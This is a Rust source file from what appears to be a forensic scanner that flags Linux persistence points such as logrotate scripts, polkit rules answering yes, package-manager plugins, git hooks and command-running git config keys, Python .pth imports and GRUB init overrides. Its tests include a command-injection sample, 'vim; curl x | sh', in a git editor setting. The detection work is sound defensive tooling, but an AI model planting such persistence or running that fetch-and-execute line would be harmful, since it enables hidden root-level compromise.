//! What was left of the Linux catalogue: the scripts logrotate runs, polkit
//! rules that say yes, the plugins of dnf and yum, git hooks and the commands
//! a git configuration names, the lines of a Python `.pth` file that are run,
//! and a kernel command line that names its own `init`.
//!
//! As in the rest: what cannot be read is said with its code, and the rest of
//! the file is still read.

use super::extra::{cut, doing_lines, owner_of, read_text, row, QUOTED_LINES};
use crate::errors::FaramirError;
use crate::event::Event;
use crate::parsers::linux::error::LinuxPersistenceError;
use crate::windows::diag;
use std::path::Path;

/// The kind of one of these files, by where it is.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    Logrotate,
    Polkit,
    PackagePlugin,
    GitHook,
    GitConfig,
    PythonPth,
    BootLoader,
}

impl Kind {
    /// The kind a file is by its path, written with either separator. None: not one of these.
    pub fn of(path: &str) -> Option<Kind> {
        let p = path.replace('\\', "/");
        let name = p.rsplit('/').next().unwrap_or("");
        if name.is_empty() {
            return None;
        }
        let under = |dir: &str| p.contains(&format!("/{dir}/")) || p.starts_with(&format!("{dir}/"));
        let is = |file: &str| p == file || p.ends_with(&format!("/{file}"));
        if is("etc/logrotate.conf") || under("etc/logrotate.d") {
            Some(Kind::Logrotate)
        } else if under("polkit-1") && (name.ends_with(".rules") || name.ends_with(".pkla")) {
            Some(Kind::Polkit)
        } else if (under("dnf-plugins") || under("yum-plugins")) && name.ends_with(".py") {
            Some(Kind::PackagePlugin)
        } else if under(".git/hooks") || (p.contains(".git/hooks/") && !p.contains("/.git/hooks/")) {
            (!name.ends_with(".sample")).then_some(Kind::GitHook)
        } else if name == ".gitconfig" || is("etc/gitconfig") || is(".git/config") || is(".config/git/config") {
            Some(Kind::GitConfig)
        } else if name.ends_with(".pth") && (under("site-packages") || under("dist-packages")) {
            Some(Kind::PythonPth)
        } else if is("etc/default/grub") || under("etc/default/grub.d") || (name == "grub.cfg" && (under("grub") || under("grub2"))) {
            Some(Kind::BootLoader)
        } else {
            None
        }
    }
}

pub fn parse(path: &Path, computer: &str, kind: Kind) -> Result<Vec<Event>, LinuxPersistenceError> {
    match kind {
        Kind::Logrotate => parse_logrotate(path, computer),
        Kind::Polkit => parse_polkit(path, computer),
        Kind::PackagePlugin => parse_package_plugin(path, computer),
        Kind::GitHook => parse_git_hook(path, computer),
        Kind::GitConfig => parse_git_config(path, computer),
        Kind::PythonPth => parse_pth(path, computer),
        Kind::BootLoader => parse_boot_loader(path, computer),
    }
}

// ─── logrotate ──────────────────────────────────────────────────────────────

/// A script of a logrotate file: its kind, the line it starts at, its lines.
pub type LogrotateScript = (String, usize, Vec<String>);

const LOGROTATE_SCRIPTS: &[&str] = &["postrotate", "prerotate", "firstaction", "lastaction", "preremove"];

/// The scripts of a logrotate file: `(kind, line it starts at, its lines)`,
/// and the line of a script that is never closed.
pub fn logrotate_scripts(text: &str) -> (Vec<LogrotateScript>, Option<usize>) {
    let mut out = Vec::new();
    let mut open: Option<(String, usize, Vec<String>)> = None;
    for (n, raw) in text.lines().enumerate() {
        let line = raw.trim();
        match &mut open {
            Some((_, _, lines)) => {
                if line == "endscript" {
                    out.extend(open.take());
                } else if !line.is_empty() && !line.starts_with('#') {
                    lines.push(line.to_string());
                }
            }
            None => {
                let word = line.split_whitespace().next().unwrap_or("");
                if LOGROTATE_SCRIPTS.contains(&word) {
                    open = Some((word.to_string(), n + 1, Vec::new()));
                }
            }
        }
    }
    let unclosed = open.as_ref().map(|(_, n, _)| *n);
    // (what a script without its end holds is still what logrotate was meant to run)
    out.extend(open);
    (out, unclosed)
}

/// `/etc/logrotate.conf`, `/etc/logrotate.d/*`: what logrotate runs, as root,
/// each time it rotates a log: one row for each script.
pub fn parse_logrotate(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let (scripts, unclosed) = logrotate_scripts(&text);
    if let Some(line) = unclosed {
        diag::record(FaramirError::LogrotateSyntax(format!("{cited}: the script that starts at line {line} has no endscript")));
    }
    let mut out = Vec::new();
    for (kind, line, lines) in scripts {
        if lines.is_empty() {
            continue;
        }
        let shown = lines.iter().take(QUOTED_LINES).map(|l| cut(l)).collect::<Vec<_>>().join("; ");
        let more = if lines.len() > QUOTED_LINES { format!(" … ({} lines)", lines.len()) } else { String::new() };
        out.push(row(path, computer, "linux:logrotate:script", "root", shown.clone(), format!("Logrotate {kind} [{cited} line {line}]: {shown}{more}")));
    }
    Ok(out)
}

// ─── polkit ─────────────────────────────────────────────────────────────────

/// A polkit rule that answers yes: whoever it names does what it names with
/// no password. `.rules` (JavaScript): a file that returns `polkit.Result.YES`.
/// `.pkla` (the older format): a section with `ResultAny`, `ResultActive` or
/// `ResultInactive` set to `yes`.
pub fn parse_polkit(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let mut out = Vec::new();
    if cited.ends_with(".pkla") {
        let (mut section, mut identity, mut action) = (String::new(), String::new(), String::new());
        let mut yes: Vec<String> = Vec::new();
        let mut flush = |section: &str, identity: &str, action: &str, yes: &mut Vec<String>| {
            if !yes.is_empty() {
                let what = format!("{identity} may {action} ({})", yes.join(", "));
                out.push(row(path, computer, "linux:polkit:rule_yes", "root", identity.to_string(), format!("Polkit Authority [{cited} {section}]: {what}")));
                yes.clear();
            }
        };
        for line in text.lines().map(str::trim) {
            if line.starts_with('[') {
                flush(&section, &identity, &action, &mut yes);
                section = line.to_string();
                identity.clear();
                action.clear();
            } else if let Some((k, v)) = line.split_once('=') {
                match (k.trim(), v.trim()) {
                    ("Identity", v) => identity = v.to_string(),
                    ("Action", v) => action = v.to_string(),
                    (k @ ("ResultAny" | "ResultActive" | "ResultInactive"), "yes") => yes.push(format!("{k}=yes")),
                    _ => {}
                }
            }
        }
        flush(&section, &identity, &action, &mut yes);
        return Ok(out);
    }
    let lines = doing_lines(&text);
    let lines: Vec<&String> = lines.iter().filter(|l| !l.starts_with("//")).collect();
    let yes = lines.iter().filter(|l| l.contains("polkit.Result.YES")).count();
    if yes == 0 {
        return Ok(out);
    }
    // what the rule looks at before it says yes
    let about: Vec<String> = lines.iter().filter(|l| l.contains("action.id") || l.contains("subject.")).take(4).map(|l| cut(l)).collect();
    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    out.push(row(path, computer, "linux:polkit:rule_yes", "root", name, format!("Polkit Rule [{cited}]: answers YES {yes} time(s){}", if about.is_empty() { String::new() } else { format!(": {}", about.join(" ")) })));
    Ok(out)
}

// ─── dnf and yum plugins ────────────────────────────────────────────────────

/// A plugin of dnf or yum: Python run as root at every use of the package manager.
pub fn parse_package_plugin(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let cited = super::evidence_path(path);
    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    // (`__init__.py` makes the folder a package, it is not a plugin)
    if name.starts_with("__") {
        return Ok(Vec::new());
    }
    let text = read_text(path)?;
    let manager = if cited.contains("yum-plugins") { "yum" } else { "dnf" };
    Ok(vec![row(path, computer, "linux:pkg:plugin", "root", name, format!("{manager} Plugin: {cited} ({} lines)", doing_lines(&text).len()))])
}

// ─── git ────────────────────────────────────────────────────────────────────

/// A hook of a git repository that is not one of the samples git leaves:
/// run by whoever uses the repository, with what they can do.
pub fn parse_git_hook(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let cited = super::evidence_path(path);
    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    let text = match read_text(path) {
        Ok(t) => t,
        Err(LinuxPersistenceError::EmptyFile(_)) => return Ok(Vec::new()),
        Err(e) => return Err(e),
    };
    let lines = doing_lines(&text);
    let what = if super::extra::looks_binary(&text) {
        "a binary, not a script".to_string()
    } else if lines.len() <= QUOTED_LINES {
        lines.iter().map(|l| cut(l)).collect::<Vec<_>>().join("; ")
    } else {
        format!("{} lines", lines.len())
    };
    Ok(vec![row(path, computer, "linux:git:hook", &owner_of(&cited), name, format!("Git Hook: {cited} ({what})"))])
}

/// Whether a key of a git configuration names something git runs. `value`
/// decides for the keys that are a command only sometimes.
fn git_key_runs(section: &str, key: &str, value: &str) -> bool {
    let (section, key) = (section.to_lowercase(), key.to_lowercase());
    let head = section.split_whitespace().next().unwrap_or("");
    let shell = value.starts_with('!') || value.chars().any(|c| matches!(c, ';' | '|' | '&' | '`' | '$'));
    match (head, key.as_str()) {
        ("core", "hookspath" | "fsmonitor" | "sshcommand" | "gitproxy" | "askpass") => true,
        ("core", "pager" | "editor") => shell,
        ("credential", "helper") => value.starts_with('!') || value.starts_with('/'),
        ("alias", _) => value.starts_with('!'),
        ("filter", "clean" | "smudge" | "process") => true,
        ("diff", "textconv" | "command") => true,
        ("merge", "driver") => true,
        ("include" | "includeif", "path") => true,
        ("sequence", "editor") => shell,
        _ => false,
    }
}

/// `.gitconfig`, `/etc/gitconfig`, `.git/config`: the keys that make git run
/// a program (`core.hooksPath`, `core.fsmonitor`, `core.sshCommand`, an alias
/// that starts with `!`, a filter, a credential helper that is a command…).
pub fn parse_git_config(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let user = owner_of(&cited);
    let mut out = Vec::new();
    let mut bad: Vec<usize> = Vec::new();
    let mut section = String::new();
    for (n, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') || line.starts_with(';') {
            continue;
        }
        if line.starts_with('[') {
            match line.find(']') {
                Some(end) => section = line[1..end].trim().to_string(),
                None => bad.push(n + 1),
            }
            continue;
        }
        let (key, value) = match line.split_once('=') {
            Some((k, v)) => (k.trim(), v.trim().trim_matches('"')),
            // (a key alone is a boolean set to true: it runs nothing)
            None if line.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '.') => continue,
            None => {
                bad.push(n + 1);
                continue;
            }
        };
        if section.is_empty() || key.is_empty() {
            bad.push(n + 1);
            continue;
        }
        if value.is_empty() || !git_key_runs(&section, key, value) {
            continue;
        }
        let head = section.split_whitespace().next().unwrap_or("").to_lowercase();
        out.push(row(path, computer, "linux:git:config_command", &user, cut(value), format!("Git Config [{cited} line {}]: {head}.{key} = {}", n + 1, cut(value))));
    }
    if !bad.is_empty() {
        diag::record(FaramirError::GitConfigSyntax(format!(
            "{cited}: {} line(s) are neither a section nor key = value (line {})",
            bad.len(),
            bad.iter().take(5).map(|n| n.to_string()).collect::<Vec<_>>().join(", ")
        )));
    }
    Ok(out)
}

// ─── Python .pth ────────────────────────────────────────────────────────────

/// The `.pth` files setuptools, virtualenv and namespace packages leave.
fn stock_pth(name: &str) -> bool {
    let n = name.to_lowercase();
    matches!(n.as_str(), "distutils-precedence.pth" | "easy-install.pth" | "setuptools.pth" | "_virtualenv.pth") || n.ends_with("-nspkg.pth")
}

/// A `.pth` file of `site-packages`: Python runs each of its lines that
/// starts with `import`, in every interpreter that starts.
pub fn parse_pth(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let name = path.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
    if stock_pth(&name) {
        return Ok(Vec::new());
    }
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let user = owner_of(&cited);
    let mut out = Vec::new();
    for (n, line) in text.lines().enumerate() {
        if line.starts_with("import ") || line.starts_with("import\t") {
            out.push(row(path, computer, "linux:python:pth_import", &user, name.clone(), format!("Python .pth [{cited} line {}]: {}", n + 1, cut(line.trim()))));
        }
    }
    Ok(out)
}

// ─── the boot loader ────────────────────────────────────────────────────────

/// What a kernel starts when nothing else is said.
const STOCK_INIT: &[&str] = &["/sbin/init", "/lib/systemd/systemd", "/usr/lib/systemd/systemd", "/bin/systemd", "/init"];

/// `init=` and `rdinit=` on the kernel command lines of a GRUB file: the
/// first program the kernel runs, as root, before anything of the system.
pub fn parse_boot_loader(path: &Path, computer: &str) -> Result<Vec<Event>, LinuxPersistenceError> {
    let text = read_text(path)?;
    let cited = super::evidence_path(path);
    let mut out = Vec::new();
    let mut said: Vec<String> = Vec::new();
    for (n, raw) in text.lines().enumerate() {
        let line = raw.trim();
        if line.starts_with('#') {
            continue;
        }
        let kernel_line = line.starts_with("GRUB_CMDLINE_LINUX") || ["linux", "linux16", "linuxefi", "kernel"].iter().any(|w| line.split_whitespace().next() == Some(w));
        if !kernel_line {
            continue;
        }
        for token in line.split(|c: char| c.is_whitespace() || c == '"' || c == '\'') {
            let Some((key, value)) = token.split_once('=') else { continue };
            if !matches!(key, "init" | "rdinit") || value.is_empty() || STOCK_INIT.contains(&value) {
                continue;
            }
            let entry = format!("{key}={value}");
            if said.contains(&entry) {
                continue;
            }
            said.push(entry.clone());
            out.push(row(path, computer, "linux:boot:init_override", "root", value.to_string(), format!("Kernel Command Line [{cited} line {}]: {entry}", n + 1)));
        }
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_kind_a_file_is_by_where_it_is() {
        for (p, k) in [
            ("/etc/logrotate.conf", Some(Kind::Logrotate)),
            ("x/[root]/etc/logrotate.d/rsyslog", Some(Kind::Logrotate)),
            (r"C:\t\etc\logrotate.d\nginx", Some(Kind::Logrotate)),
            ("/etc/polkit-1/rules.d/49-nopasswd.rules", Some(Kind::Polkit)),
            ("/var/lib/polkit-1/localauthority/50-local.d/x.pkla", Some(Kind::Polkit)),
            ("/etc/polkit-1/localauthority.conf.d/51-ubuntu-admin.conf", None),
            ("/usr/lib/python3.9/site-packages/dnf-plugins/copr.py", Some(Kind::PackagePlugin)),
            ("/usr/lib/yum-plugins/fastestmirror.py", Some(Kind::PackagePlugin)),
            ("/usr/lib/yum-plugins/fastestmirror.pyc", None),
            ("/home/ana/src/app/.git/hooks/pre-commit", Some(Kind::GitHook)),
            ("/home/ana/src/app/.git/hooks/pre-commit.sample", None),
            ("/srv/repo.git/hooks/post-receive", Some(Kind::GitHook)),
            ("/home/ana/.gitconfig", Some(Kind::GitConfig)),
            ("/etc/gitconfig", Some(Kind::GitConfig)),
            ("/home/ana/src/app/.git/config", Some(Kind::GitConfig)),
            ("/home/ana/.config/git/config", Some(Kind::GitConfig)),
            ("/home/ana/.config/other/config", None),
            ("/usr/lib/python3/dist-packages/x.pth", Some(Kind::PythonPth)),
            ("/home/ana/.local/lib/python3.11/site-packages/evil.pth", Some(Kind::PythonPth)),
            ("/tmp/x.pth", None),
            ("/etc/default/grub", Some(Kind::BootLoader)),
            ("/etc/default/grub.d/50-cloudimg-settings.cfg", Some(Kind::BootLoader)),
            ("/boot/grub/grub.cfg", Some(Kind::BootLoader)),
            ("/boot/grub2/grub.cfg", Some(Kind::BootLoader)),
            ("/home/ana/grub.cfg", None),
            ("/etc/passwd", None),
            ("", None),
        ] {
            assert_eq!(Kind::of(p), k, "{p}");
        }
    }

    #[test]
    fn the_scripts_of_a_logrotate_file() {
        let (s, unclosed) = logrotate_scripts("/var/log/x {\n  daily\n  postrotate\n    # reload\n    systemctl reload x\n\n    true\n  endscript\n  prerotate\n  endscript\n}\n");
        assert_eq!(unclosed, None);
        assert_eq!(s, vec![("postrotate".to_string(), 3, vec!["systemctl reload x".to_string(), "true".to_string()]), ("prerotate".to_string(), 9, vec![])]);
        let (s, unclosed) = logrotate_scripts("/var/log/y {\n firstaction\n  /tmp/a\n}\n");
        assert_eq!(unclosed, Some(2));
        assert_eq!(s[0].2, vec!["/tmp/a".to_string(), "}".to_string()], "what follows is taken as the script, as logrotate takes it");
        assert_eq!(logrotate_scripts("").0.len(), 0);
        // the word as part of another is not the start of a script
        assert_eq!(logrotate_scripts("nopostrotate\nsharedscripts\n").0.len(), 0);
    }

    #[test]
    fn the_keys_of_git_that_run_something() {
        assert!(git_key_runs("core", "hooksPath", "/tmp/h"));
        assert!(git_key_runs("core", "sshCommand", "ssh -i x"));
        assert!(git_key_runs("core", "fsmonitor", "/tmp/f"));
        assert!(!git_key_runs("core", "editor", "vim"));
        assert!(git_key_runs("core", "editor", "vim; curl x | sh"));
        assert!(!git_key_runs("core", "autocrlf", "true"));
        assert!(git_key_runs("alias", "st", "!sh -c 'id'"));
        assert!(!git_key_runs("alias", "st", "status -sb"));
        assert!(!git_key_runs("credential", "helper", "store"));
        assert!(git_key_runs("credential", "helper", "!f() { cat; }; f"));
        assert!(git_key_runs("credential", "helper", "/usr/local/bin/h"));
        assert!(git_key_runs("filter \"lfs\"", "smudge", "git-lfs smudge -- %f"));
        assert!(git_key_runs("includeIf \"gitdir:/x/\"", "path", "/tmp/c"));
        assert!(!git_key_runs("user", "name", "ana"));
    }

    #[test]
    fn the_pth_files_packages_leave() {
        for n in ["distutils-precedence.pth", "easy-install.pth", "zope.interface-5.4.0-nspkg.pth", "_virtualenv.pth", "Setuptools.pth"] {
            assert!(stock_pth(n), "{n}");
        }
        for n in ["evil.pth", "nspkg.pth", "distutils.pth"] {
            assert!(!stock_pth(n), "{n}");
        }
    }
}
